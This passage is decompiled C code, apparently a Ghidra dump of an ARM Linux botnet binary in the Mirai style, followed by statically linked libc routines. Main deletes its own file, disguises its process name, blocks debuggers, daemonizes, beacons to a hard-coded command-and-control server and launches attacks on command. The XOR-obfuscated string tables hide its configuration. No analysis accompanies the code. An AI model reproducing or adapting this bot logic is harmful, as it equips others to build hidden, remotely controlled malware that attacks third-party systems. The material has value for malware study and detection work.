      iVar1 = listen(__fd,1);
      if (iVar1 != -1) {
        return;
      }
    }
    close(__fd);
  }
  return;
}

// ---- main_verify_cnc @ 0000e72c ----

void main_verify_cnc(undefined4 param_1,byte param_2)

{
  byte local_39 [5];
  undefined4 local_34;
  undefined4 local_30;
  undefined4 local_2c;
  undefined4 local_28;
  undefined4 local_24;
  undefined4 local_20;
  undefined4 local_1c;
  undefined4 local_18;
  undefined4 local_14;
  
  local_14 = 0;
  local_34 = 0;
  local_30 = 0;
  local_2c = 0;
  local_28 = 0;
  local_24 = 0;
  local_20 = 0;
  local_1c = 0;
  local_18 = 0;
  local_39[0] = param_2;
  util_memcpy(&local_34,DAT_0000e7bc,4);
  util_memcpy(&local_30,local_39,1);
  util_strcpy((int)&local_30 + 1,param_1);
  send(*DAT_0000e7c0,&local_34,local_39[0] + 5,0x4000);
  return;
}

// ---- main @ 0000e7c4 ----

undefined4 main(int param_1,undefined4 *param_2)

{
  sockaddr *psVar1;
  uint *puVar2;
  uint *puVar3;
  uint *puVar4;
  char *pcVar5;
  char cVar6;
  undefined4 uVar7;
  int iVar8;
  int iVar9;
  void *__buf;
  __pid_t _Var10;
  uint uVar11;
  uint uVar12;
  int *piVar13;
  ssize_t sVar14;
  int extraout_r1;
  undefined4 uVar15;
  undefined1 auStack_59c [1024];
  fd_set local_19c;
  fd_set local_11c;
  undefined1 auStack_9c [32];
  undefined1 auStack_7c [32];
  undefined4 local_5c;
  undefined1 local_58;
  undefined1 local_57;
  void *local_54;
  undefined1 local_50;
  undefined4 local_4c;
  timeval local_48;
  timeval tStack_40;
  socklen_t local_38;
  ulong local_34;
  size_t local_30;
  ushort local_2a [3];
  
  unlink((char *)*param_2);
  local_30 = 0;
  sigemptyset((sigset_t *)&tStack_40);
  sigaddset((sigset_t *)&tStack_40,2);
  sigprocmask(0,(sigset_t *)&tStack_40,(sigset_t *)0x0);
  signal(0x11,(__sighandler_t)0x1);
  signal(5,DAT_0000ee8c);
  ensure();
  psVar1 = DAT_0000ee90;
  *(undefined4 *)(DAT_0000ee90->sa_data + 2) = DAT_0000ee94;
  psVar1->sa_data[0] = '\x16';
  psVar1->sa_data[1] = -8;
  psVar1->sa_family = 2;
  table_init();
  anti_gdb_entry(0);
  util_zero(auStack_7c,0x20);
  if ((param_1 == 2) && (iVar8 = util_strlen(param_2[1]), iVar8 < 0x20)) {
    util_strcpy(auStack_7c,param_2[1]);
    uVar15 = param_2[1];
    uVar7 = util_strlen(uVar15);
    util_zero(uVar15,uVar7);
  }
  util_strcpy(*param_2,DAT_0000ee98);
  prctl(0xf,DAT_0000ee98);
  rand_init();
  uVar7 = rand_next();
  iVar8 = util_strlen(*param_2);
  iVar9 = util_strlen(*param_2);
  __aeabi_uidivmod(uVar7,0x14 - iVar8);
  rand_alphastr(auStack_9c,iVar9 + extraout_r1);
  auStack_9c[iVar9 + extraout_r1] = 0;
  prctl(0xf,DAT_0000ee9c);
  table_unlock_val(1);
  __buf = (void *)table_retrieve_val(1,&local_30);
  write(1,__buf,local_30);
  write(1,DAT_0000eea0,1);
  table_lock_val(1);
  _Var10 = fork();
  if (0 < _Var10) {
    return 0;
  }
  setsid();
  close(0);
  close(1);
  close(2);
  attack_init();
  killer_init();
  pcVar5 = DAT_0000eeac;
  puVar3 = DAT_0000eea8;
  puVar2 = DAT_0000eea4;
LAB_0000e9d0:
  while( true ) {
    do {
      puVar4 = DAT_0000eea8;
      local_11c.fds_bits[0] = 0;
      iVar8 = 4;
      do {
        iVar9 = iVar8;
        *(undefined4 *)((int)local_11c.fds_bits + iVar9) = 0;
        iVar8 = iVar9 + 4;
      } while (iVar9 + 4 != 0x80);
      local_19c.fds_bits[0] = 0;
      iVar9 = iVar9 + -0x78;
      do {
        *(undefined4 *)((int)local_19c.fds_bits + iVar9) = 0;
        iVar9 = iVar9 + 4;
      } while (iVar9 != 0x80);
      uVar11 = *puVar2;
      if (uVar11 != 0xffffffff) {
        local_11c.fds_bits[uVar11 >> 5] = local_11c.fds_bits[uVar11 >> 5] | 1 << (uVar11 & 0x1f);
      }
      if (*puVar3 == 0xffffffff) {
        uVar11 = socket(2,1,0);
        *puVar4 = uVar11;
        if (uVar11 != 0xffffffff) {
          uVar12 = fcntl(uVar11,3,0);
          fcntl(uVar11,4,uVar12 | 0x800);
          if ((code *)*DAT_0000eeb8 != (code *)0x0) {
            (*(code *)*DAT_0000eeb8)();
          }
          psVar1 = DAT_0000ee90;
          uVar11 = *puVar4;
          *pcVar5 = '\x01';
          connect(uVar11,psVar1,0x10);
        }
      }
      if (*pcVar5 == '\0') {
        uVar11 = *puVar3;
        local_11c.fds_bits[uVar11 >> 5] = local_11c.fds_bits[uVar11 >> 5] | 1 << (uVar11 & 0x1f);
      }
      else {
        uVar11 = *puVar3;
        local_19c.fds_bits[uVar11 >> 5] = local_19c.fds_bits[uVar11 >> 5] | 1 << (uVar11 & 0x1f);
      }
      uVar12 = *puVar2;
      if ((int)uVar11 < (int)uVar12) {
        uVar11 = uVar12;
      }
      local_48.tv_sec = 10;
      local_48.tv_usec = 0;
      iVar8 = select(uVar11 + 1,&local_11c,&local_19c,(fd_set *)0x0,&local_48);
    } while (iVar8 == -1);
    if (iVar8 == 0) {
      local_2a[0] = 0;
      iVar8 = rand();
      if (iVar8 + ((int)((ulonglong)((longlong)DAT_0000eeb4 * (longlong)iVar8) >> 0x20) -
                  (iVar8 >> 0x1f)) * -6 == 0) {
        send(*puVar3,local_2a,2,0x4000);
      }
    }
    if (*pcVar5 == '\0') goto LAB_0000ebc8;
    uVar11 = *puVar3;
    iVar8 = local_19c.fds_bits[uVar11 >> 5];
    *DAT_0000eeac = '\0';
    puVar4 = DAT_0000eea8;
    if ((iVar8 >> (uVar11 & 0x1f) & 1U) == 0) break;
    local_38 = 4;
    local_34 = 0;
    iVar8 = getsockopt(uVar11,1,4,&local_34,&local_38);
    if (iVar8 == 0 && local_34 == 0) {
      cVar6 = util_strlen(auStack_7c);
      util_local_addr();
      if (cVar6 != '\0') {
        main_verify_cnc(auStack_7c,cVar6);
      }
    }
    else {
      close(*puVar4);
      *puVar4 = 0xffffffff;
      iVar8 = rand();
      sleep(iVar8 + ((int)((longlong)DAT_0000eeb0 * (longlong)iVar8 >> 0x22) - (iVar8 >> 0x1f)) *
                    -10 + 1);
    }
  }
  goto LAB_0000ed7c;
LAB_0000ebc8:
  uVar11 = *puVar3;
  if ((uVar11 == 0xffffffff) || ((local_11c.fds_bits[uVar11 >> 5] >> (uVar11 & 0x1f) & 1U) == 0))
  goto LAB_0000e9d0;
  piVar13 = __GI___errno_location();
  puVar4 = DAT_0000eea8;
  *piVar13 = 0;
  sVar14 = recv(*puVar4,local_2a,2,0x4002);
  if (sVar14 == -1) {
    if (*piVar13 == 4 || *piVar13 == 0xb) goto LAB_0000e9d0;
    teardown_connection();
  }
  else if (sVar14 == 0) goto LAB_0000ed7c;
  if (local_2a[0] == 0) {
    recv(*puVar3,local_2a,2,0x4000);
    goto LAB_0000e9d0;
  }
  uVar11 = (uint)(local_2a[0] >> 8) | (local_2a[0] & 0xff) << 8;
  local_2a[0] = (ushort)uVar11;
  if (0x400 < uVar11) {
    close(*puVar3);
    *puVar3 = 0xffffffff;
    goto LAB_0000e9d0;
  }
  *piVar13 = 0;
  sVar14 = recv(*puVar3,auStack_59c,uVar11,0x4002);
  if (sVar14 == -1) {
    if (*piVar13 == 4 || *piVar13 == 0xb) goto LAB_0000e9d0;
    teardown_connection();
  }
  else if (sVar14 == 0) goto LAB_0000ed7c;
  recv(*puVar3,local_2a,2,0x4000);
  uVar11 = (uint)(local_2a[0] >> 8) | (local_2a[0] & 0xff) << 8;
  local_2a[0] = (ushort)uVar11;
  sVar14 = recv(*puVar3,auStack_59c,uVar11,0x4000);
  if (local_2a[0] == 0) goto LAB_0000e9d0;
  if (0 < sVar14) {
    iVar8 = attack_parse(auStack_59c,local_2a[0],&local_5c);
    if (iVar8 == 0) {
      attack_start(local_5c,local_58,local_57,local_54,local_50,local_4c);
      free(local_54);
    }
    goto LAB_0000e9d0;
  }
LAB_0000ed7c:
  teardown_connection();
  goto LAB_0000e9d0;
}

// ---- table_retrieve_val @ 0000f0a8 ----

undefined4 table_retrieve_val(int param_1,uint *param_2)

{
  undefined4 uVar1;
  uint uVar2;
  
  uVar2 = param_1 * 8 + DAT_0000f0c8;
  if (param_2 != (uint *)0x0) {
    uVar2 = (uint)*(ushort *)(uVar2 + 4);
  }
  uVar1 = *(undefined4 *)(param_1 * 8 + DAT_0000f0c8);
  if (param_2 != (uint *)0x0) {
    *param_2 = uVar2;
  }
  return uVar1;
}

// ---- table_lock_val @ 0000f16c ----

void table_lock_val(int param_1)

{
  int *piVar1;
  undefined4 uVar2;
  int iVar3;
  
  piVar1 = (int *)(param_1 * 8 + DAT_0000f164);
  uVar2 = *DAT_0000f168;
  if ((short)piVar1[1] != 0) {
    iVar3 = 0;
    do {
      *(byte *)(iVar3 + *piVar1) = (byte)uVar2 ^ *(byte *)(iVar3 + *piVar1);
      *(byte *)(iVar3 + *piVar1) = (byte)((uint)uVar2 >> 8) ^ *(byte *)(iVar3 + *piVar1);
      *(byte *)(iVar3 + *piVar1) = (byte)((uint)uVar2 >> 0x10) ^ *(byte *)(iVar3 + *piVar1);
      *(byte *)(iVar3 + *piVar1) = (byte)((uint)uVar2 >> 0x18) ^ *(byte *)(iVar3 + *piVar1);
      iVar3 = iVar3 + 1;
    } while (iVar3 < (int)(uint)*(ushort *)(piVar1 + 1));
  }
  return;
}

// ---- table_unlock_val @ 0000f170 ----

void table_unlock_val(int param_1)

{
  int *piVar1;
  undefined4 uVar2;
  int iVar3;
  
  piVar1 = (int *)(param_1 * 8 + DAT_0000f164);
  uVar2 = *DAT_0000f168;
  if ((short)piVar1[1] != 0) {
    iVar3 = 0;
    do {
      *(byte *)(iVar3 + *piVar1) = (byte)uVar2 ^ *(byte *)(iVar3 + *piVar1);
      *(byte *)(iVar3 + *piVar1) = (byte)((uint)uVar2 >> 8) ^ *(byte *)(iVar3 + *piVar1);
      *(byte *)(iVar3 + *piVar1) = (byte)((uint)uVar2 >> 0x10) ^ *(byte *)(iVar3 + *piVar1);
      *(byte *)(iVar3 + *piVar1) = (byte)((uint)uVar2 >> 0x18) ^ *(byte *)(iVar3 + *piVar1);
      iVar3 = iVar3 + 1;
    } while (iVar3 < (int)(uint)*(ushort *)(piVar1 + 1));
  }
  return;
}

// ---- add_entry @ 0000f174 ----

void add_entry(int param_1,undefined4 param_2,size_t param_3)

{
  int iVar1;
  void *pvVar2;
  
  pvVar2 = malloc(param_3);
  util_memcpy(pvVar2,param_2,param_3);
  iVar1 = DAT_0000f1c0;
  *(short *)(param_1 * 8 + DAT_0000f1c0 + 4) = (short)param_3;
  *(void **)(iVar1 + param_1 * 8) = pvVar2;
  return;
}

// ---- table_init @ 0000f1c4 ----

void table_init(void)

{
  add_entry(0,DAT_0000f204,0x11);
  add_entry(1,DAT_0000f208,0xf);
  add_entry(2,DAT_0000f20c,0x19);
  return;
}

// ---- util_strlen @ 0000f210 ----

void util_strlen(char *param_1)

{
  int iVar1;
  
  if (*param_1 == '\0') {
    return;
  }
  iVar1 = 0;
  do {
    iVar1 = iVar1 + 1;
  } while (param_1[iVar1] != '\0');
  return;
}

// ---- util_strcpy @ 0000f238 ----

int util_strcpy(undefined1 *param_1,char *param_2)

{
  undefined1 *puVar1;
  char cVar2;
  int iVar3;
  
  cVar2 = *param_2;
  puVar1 = param_1;
  if (cVar2 == '\0') {
    iVar3 = 0;
  }
  else {
    iVar3 = 0;
    do {
      param_1[iVar3] = cVar2;
      iVar3 = iVar3 + 1;
      cVar2 = param_2[iVar3];
      puVar1 = puVar1 + 1;
    } while (cVar2 != '\0');
  }
  *puVar1 = 0;
  return iVar3;
}

// ---- util_memcpy @ 0000f27c ----

void util_memcpy(int param_1,int param_2,int param_3)

{
  int iVar1;
  
  if (param_3 == 0) {
    return;
  }
  iVar1 = 0;
  do {
    *(undefined1 *)(iVar1 + param_1) = *(undefined1 *)(iVar1 + param_2);
    iVar1 = iVar1 + 1;
  } while (iVar1 != param_3);
  return;
}

// ---- util_zero @ 0000f2a0 ----

void util_zero(int param_1,int param_2)

{
  int iVar1;
  
  if (param_2 == 0) {
    return;
  }
  iVar1 = 0;
  do {
    *(undefined1 *)(iVar1 + param_1) = 0;
    iVar1 = iVar1 + 1;
  } while (iVar1 != param_2);
  return;
}

// ---- util_atoi @ 0000f2c4 ----

uint util_atoi(byte *param_1)

{
  uint uVar1;
  int iVar2;
  int iVar3;
  
  uVar1 = (uint)*param_1;
  if (uVar1 != 0) {
    iVar2 = 0;
    iVar3 = 1;
    do {
      if (uVar1 == 0x2d) {
        iVar3 = -1;
      }
      else {
        if (9 < uVar1 - 0x30) break;
        iVar2 = iVar2 * 10 + uVar1 + -0x30;
      }
      param_1 = param_1 + 1;
      uVar1 = (uint)*param_1;
    } while (uVar1 != 0);
    uVar1 = iVar2 * iVar3;
  }
  return uVar1;
}

// ---- util_local_addr @ 0000f328 ----

undefined4 util_local_addr(void)

{
  int *piVar1;
  int __fd;
  undefined4 uVar2;
  sockaddr local_24;
  socklen_t local_14;
  
  local_14 = 0x10;
  piVar1 = __GI___errno_location();
  *piVar1 = 0;
  __fd = socket(2,2,0);
  if (__fd == -1) {
    local_24.sa_data[2] = '\0';
    local_24.sa_data[3] = '\0';
    local_24.sa_data[4] = '\0';
    local_24.sa_data[5] = '\0';
  }
  else {
    builtin_strncpy(local_24.sa_data + 2,"\b\b\b\b",4);
    local_24.sa_family = 2;
    local_24.sa_data[0] = '\0';
    local_24.sa_data[1] = '5';
    connect(__fd,&local_24,0x10);
    getsockname(__fd,&local_24,&local_14);
    close(__fd);
  }
  uVar2._0_1_ = local_24.sa_data[2];
  uVar2._1_1_ = local_24.sa_data[3];
  uVar2._2_1_ = local_24.sa_data[4];
  uVar2._3_1_ = local_24.sa_data[5];
  return uVar2;
}

// ---- prctl @ 0000f800 ----

int prctl(int __option,...)

{
  int iVar1;
  undefined4 in_r1;
  int extraout_r2;
  int extraout_r3;
  
  software_interrupt(0);
  if (0xfffff000 < (uint)__option) {
    iVar1 = __aeabi_read_tp(__option,in_r1,__option,DAT_0000f840);
    *(int *)(iVar1 + *(int *)(extraout_r3 + 0xf830)) = -extraout_r2;
    __option = -1;
  }
  return __option;
}

// ---- fd_to_DIR @ 0000fb58 ----

undefined4 * fd_to_DIR(undefined4 param_1,uint param_2)

{
  undefined4 *__ptr;
  void *pvVar1;
  undefined4 uVar2;
  undefined4 uVar3;
  undefined4 uVar4;
  undefined4 uVar5;
  undefined4 *puVar6;
  undefined4 uVar7;
  int iVar8;
  
  __ptr = (undefined4 *)malloc(0x30);
  iVar8 = DAT_0000fc20 + 0xfb80;
  if (__ptr != (undefined4 *)0x0) {
    uVar5 = 0;
    __ptr[1] = 0;
    __ptr[4] = 0;
    __ptr[2] = 0;
    if (param_2 < 0x200) {
      uVar5 = 0x200;
    }
    __ptr[5] = param_2;
    if (param_2 < 0x200) {
      __ptr[5] = uVar5;
    }
    *__ptr = param_1;
    pvVar1 = calloc(1,__ptr[5]);
    __ptr[3] = pvVar1;
    if (pvVar1 == (void *)0x0) {
      free(__ptr);
      __ptr = (undefined4 *)0x0;
    }
    else {
      puVar6 = (undefined4 *)(iVar8 + DAT_0000fc24);
      uVar2 = puVar6[1];
      uVar4 = puVar6[2];
      uVar7 = puVar6[3];
      uVar5 = puVar6[4];
      uVar3 = puVar6[5];
      __ptr[6] = *puVar6;
      __ptr[7] = uVar2;
      __ptr[8] = uVar4;
      __ptr[9] = uVar7;
      __ptr[10] = uVar5;
      __ptr[0xb] = uVar3;
    }
  }
  return __ptr;
}

// ---- fdopendir @ 0000fcec ----

DIR * fdopendir(int __fd)

{
  int iVar1;
  uint uVar2;
  DIR *pDVar3;
  int extraout_r2;
  int iVar4;
  int extraout_r2_00;
  int iVar5;
  int extraout_r3;
  stat sStack_68;
  
  iVar1 = fstat(__fd,&sStack_68);
  if (iVar1 == 0) {
    if ((sStack_68.st_mode & 0xf000) == 0x4000) {
      uVar2 = fcntl(__fd,3);
      if (uVar2 == 0xffffffff) {
        return (DIR *)0x0;
      }
      if ((uVar2 & 3) != 1) {
        pDVar3 = (DIR *)fd_to_DIR(__fd,sStack_68.st_blksize);
        return pDVar3;
      }
      iVar1 = __aeabi_read_tp();
      iVar4 = *(int *)(extraout_r2_00 + 0xfd60);
      iVar5 = extraout_r3 + 0x15;
    }
    else {
      iVar1 = __aeabi_read_tp();
      iVar4 = *(int *)(extraout_r2 + 0xfd28);
      iVar5 = 0x14;
    }
    *(int *)(iVar1 + iVar4) = iVar5;
  }
  return (DIR *)0x0;
}

// ---- fgets @ 000119c4 ----

char * fgets(char *__s,int __n,FILE *__stream)

{
  int iVar1;
  char *pcVar2;
  undefined4 uVar3;
  undefined4 extraout_r1;
  undefined4 extraout_r1_00;
  int extraout_r2;
  int *extraout_r2_00;
  int *piVar4;
  int *extraout_r2_01;
  int iVar5;
  uint uVar6;
  uint uVar7;
  _IO_FILE *p_Var8;
  bool bVar9;
  
  p_Var8 = __stream->_chain;
  if (p_Var8 == (_IO_FILE *)0x0) {
    iVar1 = __aeabi_read_tp();
    if (*(int *)(extraout_r2 + 0x40) != iVar1 + -0x490) {
      uVar3 = 1;
      piVar4 = (int *)(extraout_r2 + 0x38);
      do {
        iVar5 = *piVar4;
        bVar9 = true;
        if (iVar5 != 0) goto LAB_00011a28;
        (*(code *)&SUB_ffff0fc0)(0,uVar3);
        uVar3 = extraout_r1;
        piVar4 = extraout_r2_00;
      } while (!bVar9);
      iVar5 = 0;
LAB_00011a28:
      if (iVar5 != 0) {
        __lll_lock_wait_private((int *)(extraout_r2 + 0x38));
      }
      __stream->_old_offset = iVar1 + -0x490;
    }
    __stream->_flags2 = __stream->_flags2 + 1;
  }
  pcVar2 = fgets_unlocked(__s,__n,__stream);
  if ((p_Var8 == (_IO_FILE *)0x0) &&
     (iVar1 = __stream->_flags2 + -1, __stream->_flags2 = iVar1, iVar1 == 0)) {
    __stream->_old_offset = 0;
    do {
      uVar7 = __stream->_fileno;
      uVar3 = 0;
      piVar4 = &__stream->_fileno;
      do {
        uVar6 = *piVar4;
        bVar9 = uVar7 <= uVar6;
        if (uVar6 != uVar7) break;
        (*(code *)&SUB_ffff0fc0)(uVar7,uVar3);
        uVar3 = extraout_r1_00;
        piVar4 = extraout_r2_01;
        uVar6 = uVar7;
      } while (!bVar9);
    } while (uVar6 != uVar7);
    if (1 < (int)uVar6) {
      software_interrupt(0);
    }
  }
  return pcVar2;
}

// ---- fflush_unlocked @ 00011d90 ----

int fflush_unlocked(FILE *__stream)

{
  ushort uVar1;
  int iVar2;
  uint *puVar3;
  undefined4 uVar4;
  undefined4 extraout_r1;
  uint uVar5;
  undefined4 extraout_r1_00;
  undefined4 extraout_r1_01;
  uint extraout_r1_02;
  uint extraout_r1_03;
  uint extraout_r1_04;
  uint extraout_r1_05;
  int *extraout_r2;
  uint *extraout_r2_00;
  int *piVar6;
  int *extraout_r2_01;
  uint *puVar7;
  uint *extraout_r2_02;
  ushort *puVar8;
  ushort *extraout_r2_03;
  uint *extraout_r2_04;
  int iVar9;
  uint uVar10;
  uint uVar11;
  int iVar12;
  int *piVar13;
  ushort *puVar14;
  int iVar15;
  int iVar16;
  bool bVar17;
  undefined8 uVar18;
  
  iVar15 = DAT_00012124 + 0x11da4;
  if (__stream == *(FILE **)(iVar15 + DAT_00012128)) {
    uVar1 = 0;
  }
  else {
    uVar1 = 0x100;
    if (__stream != (FILE *)0x0) {
      uVar1 = (ushort)__stream->_flags;
      if ((uVar1 & 0x40) == 0) {
        return uVar1 & 0x40;
      }
      iVar15 = __stdio_wcommit();
      if (iVar15 != 0) {
        return -1;
      }
      *(ushort *)&__stream->_flags = (ushort)__stream->_flags & 0xffbf;
      __stream->_IO_buf_base = __stream->_IO_read_end;
      return 0;
    }
  }
  piVar13 = *(int **)(iVar15 + DAT_0001212c);
  iVar2 = __aeabi_read_tp();
  iVar2 = iVar2 + -0x490;
  if (piVar13[2] != iVar2) {
    uVar4 = 1;
    piVar6 = piVar13;
    do {
      iVar9 = *piVar6;
      bVar17 = true;
      if (iVar9 != 0) goto LAB_00011e18;
      (*(code *)&SUB_ffff0fc0)(0,uVar4);
      uVar4 = extraout_r1;
      piVar6 = extraout_r2;
    } while (!bVar17);
    iVar9 = 0;
LAB_00011e18:
    if (iVar9 != 0) {
      __lll_lock_wait_private(piVar13);
    }
    piVar13[2] = iVar2;
  }
  puVar3 = *(uint **)(iVar15 + DAT_0001212c);
  uVar5 = puVar3[1];
  **(int **)(iVar15 + DAT_00012130) = **(int **)(iVar15 + DAT_00012130) + 1;
  if (uVar5 == 0) {
    puVar3[2] = 0;
    do {
      uVar5 = *puVar3;
      uVar4 = 0;
      puVar7 = puVar3;
      do {
        uVar10 = *puVar7;
        bVar17 = uVar5 <= uVar10;
        if (uVar10 != uVar5) break;
        (*(code *)&SUB_ffff0fc0)(uVar5,uVar4);
        uVar4 = extraout_r1_00;
        puVar7 = extraout_r2_00;
        uVar10 = uVar5;
      } while (!bVar17);
    } while (uVar10 != uVar5);
    if (1 < (int)uVar10) {
      software_interrupt(0);
    }
  }
  piVar13 = *(int **)(iVar15 + DAT_00012134);
  if (piVar13[2] != iVar2) {
    uVar4 = 1;
    piVar6 = piVar13;
    do {
      iVar9 = *piVar6;
      bVar17 = true;
      if (iVar9 != 0) goto LAB_00011ef4;
      (*(code *)&SUB_ffff0fc0)(0,uVar4);
      uVar4 = extraout_r1_01;
      piVar6 = extraout_r2_01;
    } while (!bVar17);
    iVar9 = 0;
LAB_00011ef4:
    if (iVar9 != 0) {
      __lll_lock_wait_private(piVar13);
    }
    piVar13[2] = iVar2;
  }
  puVar3 = *(uint **)(iVar15 + DAT_00012134);
  uVar5 = puVar3[1];
  puVar14 = (ushort *)**(undefined4 **)(iVar15 + DAT_00012128);
  if (uVar5 == 0) {
    puVar3[2] = 0;
    do {
      uVar10 = *puVar3;
      uVar5 = 0;
      puVar7 = puVar3;
      do {
        uVar11 = *puVar7;
        bVar17 = uVar10 <= uVar11;
        if (uVar11 != uVar10) break;
        (*(code *)&SUB_ffff0fc0)(uVar10,uVar5);
        uVar5 = extraout_r1_02;
        puVar7 = extraout_r2_02;
        uVar11 = uVar10;
      } while (!bVar17);
    } while (uVar11 != uVar10);
    if (1 < (int)uVar11) {
      uVar5 = uVar5 + 0x81;
      software_interrupt(0);
    }
  }
  iVar9 = DAT_00012138;
  iVar16 = 0;
  do {
    if (puVar14 == (ushort *)0x0) {
      _stdio_openlist_dec_use();
      return iVar16;
    }
    if ((*puVar14 & 0x40) != 0) {
      if (**(int **)(iVar15 + iVar9) != 2) {
        if (*(int *)(puVar14 + 0x20) != iVar2) {
          uVar5 = 1;
          puVar8 = puVar14 + 0x1c;
          do {
            iVar12 = *(int *)puVar8;
            bVar17 = true;
            if (iVar12 != 0) goto LAB_00011ff0;
            (*(code *)&SUB_ffff0fc0)(0,uVar5);
            uVar5 = extraout_r1_03;
            puVar8 = extraout_r2_03;
          } while (!bVar17);
          iVar12 = 0;
LAB_00011ff0:
          if (iVar12 != 0) {
            __lll_lock_wait_private(puVar14 + 0x1c);
            uVar5 = extraout_r1_04;
          }
          *(int *)(puVar14 + 0x20) = iVar2;
        }
        *(int *)(puVar14 + 0x1e) = *(int *)(puVar14 + 0x1e) + 1;
      }
      if ((((uVar1 | *puVar14) ^ 0x140) & 0x340) == 0) {
        uVar18 = __stdio_wcommit(puVar14,uVar5);
        uVar5 = (uint)((ulonglong)uVar18 >> 0x20);
        if ((int)uVar18 == 0) {
          *(undefined4 *)(puVar14 + 0xe) = *(undefined4 *)(puVar14 + 4);
          *puVar14 = *puVar14 & 0xffbf;
        }
        else {
          iVar16 = -1;
        }
      }
      if ((**(int **)(iVar15 + iVar9) != 2) &&
         (iVar12 = *(int *)(puVar14 + 0x1e), *(int *)(puVar14 + 0x1e) = iVar12 + -1,
         iVar12 + -1 == 0)) {
        puVar14[0x20] = 0;
        puVar14[0x21] = 0;
        do {
          uVar10 = *(uint *)(puVar14 + 0x1c);
          uVar5 = 0;
          puVar3 = (uint *)(puVar14 + 0x1c);
          do {
            uVar11 = *puVar3;
            bVar17 = uVar10 <= uVar11;
            if (uVar11 != uVar10) break;
            (*(code *)&SUB_ffff0fc0)(uVar10);
            uVar5 = extraout_r1_05;
            puVar3 = extraout_r2_04;
            uVar11 = uVar10;
          } while (!bVar17);
        } while (uVar11 != uVar10);
        if (1 < (int)uVar11) {
          uVar5 = uVar5 + 0x81;
          software_interrupt(0);
        }
      }
    }
    puVar14 = *(ushort **)(puVar14 + 0x10);
  } while( true );
}

// ---- fgets_unlocked @ 0001213c ----

char * fgets_unlocked(char *__s,int __n,FILE *__stream)

{
  uint uVar1;
  byte *pbVar2;
  uint uVar3;
  byte *pbVar4;
  
  pbVar4 = (byte *)__s;
  if (0 < __n) {
    do {
      __n = __n + -1;
      if (__n == 0) break;
      pbVar2 = (byte *)__stream->_IO_write_base;
      if (pbVar2 < __stream->_IO_write_end) {
        uVar3 = (uint)*pbVar2;
        *pbVar4 = *pbVar2;
        __stream->_IO_write_base = (char *)(pbVar2 + 1);
      }
      else {
        uVar1 = fgetc_unlocked(__stream);
        uVar3 = uVar1 & 0xff;
        if (uVar1 == 0xffffffff) {
          if ((__stream->_flags & 8) != 0) {
            return (char *)0x0;
          }
          break;
        }
        *pbVar4 = (byte)uVar1;
      }
      pbVar4 = pbVar4 + 1;
    } while (uVar3 != 10);
    if (__s < pbVar4) {
      *pbVar4 = 0;
      return __s;
    }
  }
  return (char *)0x0;
}

// ---- fputs_unlocked @ 000121dc ----

int fputs_unlocked(char *__s,FILE *__stream)

{
  size_t __n;
  size_t sVar1;
  
  __n = strlen(__s);
  sVar1 = fwrite_unlocked(__s,1,__n,__stream);
  if (sVar1 != __n) {
    sVar1 = 0xffffffff;
  }
  return sVar1;
}

// ---- tcgetattr @ 000126f0 ----

int tcgetattr(int __fd,termios *__termios_p)

{
  int iVar1;
  void *__s;
  tcflag_t local_34;
  tcflag_t local_30;
  tcflag_t local_2c;
  tcflag_t local_28;
  cc_t local_24;
  undefined1 auStack_23 [19];
  
  iVar1 = ioctl(__fd,DAT_00012768,&local_34);
  if (iVar1 == 0) {
    __termios_p->c_oflag = local_30;
    __termios_p->c_cflag = local_2c;
    __termios_p->c_lflag = local_28;
    __termios_p->c_iflag = local_34;
    __termios_p->c_line = local_24;
    __s = mempcpy(__termios_p->c_cc,auStack_23,0x13);
    memset(__s,0,0xd);
  }
  return iVar1;
}

// ---- initstate @ 000143e4 ----

char * initstate(uint __seed,char *__statebuf,size_t __statelen)

{
  int iVar1;
  int iVar2;
  int32_t *piVar3;
  undefined1 auStack_30 [20];
  
  iVar1 = DAT_00014488 + 0x143f8;
  iVar2 = iVar1 + DAT_0001448c;
  (**(code **)(iVar1 + DAT_00014494))(auStack_30,*(undefined4 *)(iVar1 + DAT_00014490),iVar2);
  (**(code **)(iVar1 + DAT_00014498))(iVar2);
  piVar3 = ((random_data *)(iVar1 + DAT_0001449c))->state;
  initstate_r(__seed,__statebuf,__statelen,(random_data *)(iVar1 + DAT_0001449c));
  (**(code **)(iVar1 + DAT_000144a0))(auStack_30,1);
  return (char *)(piVar3 + -1);
}

// ---- initstate_r @ 000146b0 ----

int initstate_r(uint __seed,char *__statebuf,size_t __statelen,random_data *__buf)

{
  int iVar1;
  undefined4 uVar2;
  int iVar3;
  int extraout_r3;
  int extraout_r3_00;
  int iVar4;
  int32_t *piVar5;
  
  if (__statelen < 0x80) {
    if (__statelen < 0x20) {
      if (__statelen < 8) {
        iVar4 = __aeabi_read_tp();
        *(undefined4 *)(iVar4 + *(int *)(extraout_r3_00 + 0x14778)) = 0x16;
        *(undefined4 *)(iVar4 + *(int *)(DAT_000147a4 + 0x14788)) = 0x16;
        return -1;
      }
      iVar4 = 0;
    }
    else if (__statelen < 0x40) {
      iVar4 = 1;
    }
    else {
      iVar4 = 2;
    }
  }
  else if (__statelen < 0x100) {
    iVar4 = 3;
  }
  else {
    iVar4 = 4;
  }
  iVar3 = DAT_00014798 + 0x146c4 + DAT_0001479c;
  iVar1 = *(int *)(iVar3 + iVar4 * 4 + 0x14);
  piVar5 = (int32_t *)(__statebuf + 4);
  uVar2 = *(undefined4 *)(iVar3 + iVar4 * 4);
  __buf->rand_deg = (int)(piVar5 + iVar1);
  *(char *)((int)&__buf->rand_type + 2) = (char)uVar2;
  *(char *)((int)&__buf->rand_type + 1) = (char)iVar1;
  *(char *)&__buf->rand_type = (char)iVar4;
  __buf->state = piVar5;
  srandom_r(__seed,__buf);
  iVar1 = extraout_r3;
  if (iVar4 != 0) {
    iVar1 = ((int)__buf->rptr - (int)piVar5 >> 2) * 5 + iVar4;
  }
  __statebuf[0] = '\0';
  __statebuf[1] = '\0';
  __statebuf[2] = '\0';
  __statebuf[3] = '\0';
  if (iVar4 != 0) {
    *(int *)__statebuf = iVar1;
  }
  return 0;
}

// ---- nprocessors_onln @ 00014b6c ----

int nprocessors_onln(void)

{
  int iVar1;
  int iVar2;
  int iVar3;
  char *pcVar4;
  int iVar5;
  int iVar6;
  int iVar7;
  undefined4 *local_24 [2];
  
  iVar5 = DAT_00014c94 + 0x14b80;
  iVar6 = 0;
  local_24[0] = (undefined4 *)0x0;
  iVar1 = __GI_config_open(iVar5 + DAT_00014c98);
  iVar3 = DAT_00014ca0;
  if (iVar1 == 0) {
    iVar1 = __GI_config_open(iVar5 + DAT_00014ca8);
    if (iVar1 == 0) {
      iVar6 = 0;
    }
    else {
